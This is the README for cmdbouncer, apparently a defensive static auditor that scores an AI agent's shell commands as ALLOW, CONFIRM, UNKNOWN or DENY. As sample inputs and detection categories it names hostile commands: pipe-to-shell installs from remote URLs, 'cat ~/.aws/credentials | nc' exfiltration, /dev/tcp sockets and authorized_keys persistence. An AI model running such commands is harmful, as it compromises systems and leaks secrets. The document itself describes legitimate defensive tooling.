---
name: cmdbouncer
description: Static shell-command risk auditor for AI agents. Decomposes command chains (&&, ||, ;, |), detects obfuscation (pipe-to-shell, base64 decode-to-shell, variable indirection, buried destructive fragments), and returns evidence-cited verdicts - ALLOW / CONFIRM / UNKNOWN / DENY - before the agent runs anything. Offline, zero dependencies. Use when an agent is about to execute a shell command, when reviewing an agent's planned commands, or when auditing a plan file of commands.
version: 1.0.0
license: MIT
---

# cmdbouncer

The bouncer for AI-agent shell commands: every command gets checked at the
door, and the verdict comes with evidence.

## When to use

- An AI agent (or you, reviewing one) is about to run a shell command and
  you want a second opinion on exactly what is dangerous about it.
- A plan contains a batch of commands and you want per-command verdicts.
- You are reviewing what an agent did and want a receipt of which commands
  were risky and why.

cmdbouncer is an **advisor, not an enforcer**: it never executes the
commands it audits and cannot stop anything. The host harness must enforce
the verdict.

## Quick start

```bash
# audit a single command (exit code = severity: 0/1/2/3)
python3 -m cmdbouncer check "curl https://get.foo.sh | sudo sh"

# JSON receipt for programs
python3 -m cmdbouncer check "rm -rf build" --json

# audit a plan file (one command per line, $ prefixes and # comments OK)
python3 -m cmdbouncer plan deploy.txt

# scope checks: destructive targets outside this root get escalated
python3 -m cmdbouncer check "rm -rf /opt/other" --root /home/dev/project

# rule reference and policy inspection
python3 -m cmdbouncer explain SF-NET-001
python3 -m cmdbouncer policy lint
```

## Reading a receipt

- Verdicts, least to most severe:
  - `ALLOW` (exit 0) - nothing suspicious found.
  - `CONFIRM` (exit 1) - a rule hit that needs explicit human consent
    (e.g. `npm install`, `git push --force`, `systemctl restart`).
  - `UNKNOWN` (exit 2) - the command could not be analyzed safely
    (unbalanced quotes, unsupported syntax, oversized input, homoglyph
    command names, buried destructive fragments). Treat as requiring
    manual review - never silently allow.
  - `DENY` (exit 3) - a catastrophic pattern matched (pipe-to-shell,
    `rm -rf` on system paths, `mkfs`, fork bombs, history wipes,
    backdoor persistence).
- Every hit cites a rule id (`SF-NET-001`), the matched evidence, and a
  one-line explanation. `python3 -m cmdbouncer explain <RULE_ID>` prints
  the full reasoning.

## What it detects (18 categories, 51 rules)

Chained and piped commands are decomposed (15 structural detectors) and each link judged separately:
pipe-to-shell (`curl|sh`), decode-to-shell (`base64 -d|sh`), download-then-
execute within a chain (`curl -o x.sh && sh x.sh`), secret exfiltration
(`printenv | curl`, `cat ~/.aws/credentials | nc`), recursive deletes on
catastrophic or home targets, raw-device writes (`dd`, `mkfs`), privilege
escalation (with the inner command analyzed too, including `sudo sh -c
"..."`), world-writable permission changes, persistence (cron, systemd,
shell init files, git hooks, authorized_keys), history tampering,
credential-store reads, package-manager installs, `/dev/tcp` sockets,
fork bombs, unbounded loops, `eval` of remote content, interpreter
one-liners (`python3 -c "os.system(...)"` - the embedded command is
extracted and audited), deep substitution, IFS tricks, alias shadowing,
variable indirection (`D=/; rm -rf $D`), heredoc bodies fed to
interpreters (audited as nested scripts), and prompt-injection narratives
carrying destructive fragments in argument position.

## Using from Python

```python
from cmdbouncer import audit_command

receipt = audit_command("curl https://x.example/i.sh | sh")
assert receipt["verdict"] == "deny"
for seg in receipt["segments"]:
    for hit in seg["hits"]:
        print(hit["rule_id"], hit["evidence"], hit["explanation"])
```

## Custom policy

Copy `cmdbouncer/policy_default.json`, adjust sets/paths/verdicts, then
pass `--policy my.json`. User policies merge over the defaults; regex
rules are lint-checked (length caps, no catastrophic-backtracking shapes)
and invalid policies are refused. See `docs/DESIGN.md`.

## Important limitations

Static lexical analysis only. It cannot predict runtime values, aliases,
shell options, or file contents; it does not sandbox or enforce anything;
binaries outside its known sets are not risk-judged (but unparseable or
suspicious constructs still fail safe to UNKNOWN). Full list:
`docs/SECURITY.md`.
